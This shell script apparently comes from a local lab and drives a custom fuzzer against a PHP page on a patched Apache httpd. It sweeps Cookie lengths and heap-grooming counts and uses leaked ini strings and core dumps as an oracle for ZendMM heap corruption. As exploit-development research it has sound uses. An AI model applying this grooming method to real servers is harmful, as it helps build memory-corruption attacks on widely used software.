#!/bin/sh
# Sweep the Cookie length against leak.php, which prints three ini values verbatim.
#
# leak.php does session_start() and var_export($_SESSION), and PHP prints the stored text of
# session.serialize_handler in its "Cannot find session serialization handler" warning, while the
# Set-Cookie header carries session.name and session.cache_limiter. Three per-directory ini values
# therefore come back on every response as text, which is the sharpest oracle the lab has. If a
# given Cookie shape makes ZendMM hand the Cookie's next allocation to the chunk in front of one of
# those entries, the length byte lands inside that entry's value and the printed string changes
# while everything else stays put. The point of the sweep is a shape whose three strings differ from
# the baseline; the entry index whose text moves says which chunk the free list reached.
#
# usage: [PORT=8860] [LENS="8 16 24 ..."] [ARGS=<extra labfuzz flags>] sh tmp/lab/lensweep.sh
set -u
cd . || exit 1
PFX=./tmp/httpd-lab
LAB=./tmp/lab
PORT="${PORT:-8860}"
DOC="${DOC:-$LAB/htdocs}"
CONF=$LAB/fast.conf.$PORT
PIDF=$LAB/fast.$PORT.pid
CDIR=$LAB/cores-lensweep
DDIR=$LAB/ls$PORT
OUT=$LAB/lensweep.out
mkdir -p "$CDIR" "$DDIR" "$LAB/logs"
[ -f "$PIDF" ] && kill -9 "$(cat "$PIDF")" 2>/dev/null
rm -f "$CONF" "$PIDF" "$OUT"
: > "$OUT"
sed -e "s/^Listen 127.0.0.1:[0-9]*/Listen 127.0.0.1:$PORT/" \
    -e "s#^PidFile .*#PidFile \"$PIDF\"#" \
    -e "s#^ErrorLog .*#ErrorLog \"$LAB/fast_log.$PORT\"#" \
    -e "s#^DocumentRoot .*#DocumentRoot \"$DOC\"#" \
    -e "s#^<Directory \"[^\"]*htdocs\">#<Directory \"$DOC\">#" \
    "$LAB/gdb.conf" > "$CONF"
setsid sh -c "cd '$CDIR' && ulimit -c unlimited; exec env LD_LIBRARY_PATH=$PFX/lib setarch -R \
    '$PFX/bin/httpd' -d '$LAB' -f '$CONF' -DFOREGROUND" >/dev/null 2>&1 &
SPID=$!
bin/portwait 127.0.0.1:$PORT 25s || echo "WARN httpd did not listen on $PORT"

for L in ${LENS:-16 20 24 28 31 40 48 56 64 80 96 120}; do
    for G in ${GROOMS:-0 26}; do
        rm -f "$CDIR"/core
        for c in $(ps -o pid=,stat= --ppid "$SPID" 2>/dev/null | awk '$2 !~ /Z/ {print $1}'); do
            kill -9 "$c" 2>/dev/null
        done
        sleep 0.25
        rm -rf "$DDIR"; mkdir -p "$DDIR"
        res=$(LD_LIBRARY_PATH=$PFX/lib ./bin/labfuzz -timeout 30s -host "127.0.0.1:$PORT" \
            -chunked -mode mix -cmode progress -size 1048576 -path /leak.php \
            -cklen "$L" -ckgroom "$G" ${ARGS:-} -dump "$DDIR" 2>&1 | tr '\n' ' ')
        # The newest consumer body holds the three ini strings; the .hdr sidecar holds two more.
        body=$(ls -S "$DDIR"/*.html 2>/dev/null | head -1)
        handler=$(sed -n 's/.*serialization handler "\([^"]*\)".*/\1/p' "$body" 2>/dev/null | head -1)
        sname=$(sed -n 's/^Set-Cookie: \([^=;]*\)=.*/\1/p' "$DDIR"/*.hdr 2>/dev/null | sort -u | tr '\n' ',')
        cache=$(sed -n 's/^Cache-Control: \([^,]*\).*/\1/p' "$DDIR"/*.hdr 2>/dev/null | sort -u | tr '\n' ',')
        sig="h=${handler%% *} n=${sname%%,*} c=${cache%%,*}"
        core=no
        [ -f "$CDIR"/core ] && core=CORE
        echo "LEN=$L GROOM=$G $core $sig | $(echo "$res" | sed 's/rep=0 //')" | tee -a "$OUT"
    done
done
kill -9 "$SPID" 2>/dev/null
echo "LENSWEEPDONE distinct=$(cut -d'|' -f2 "$OUT" | sort -u | wc -l) out=$OUT"
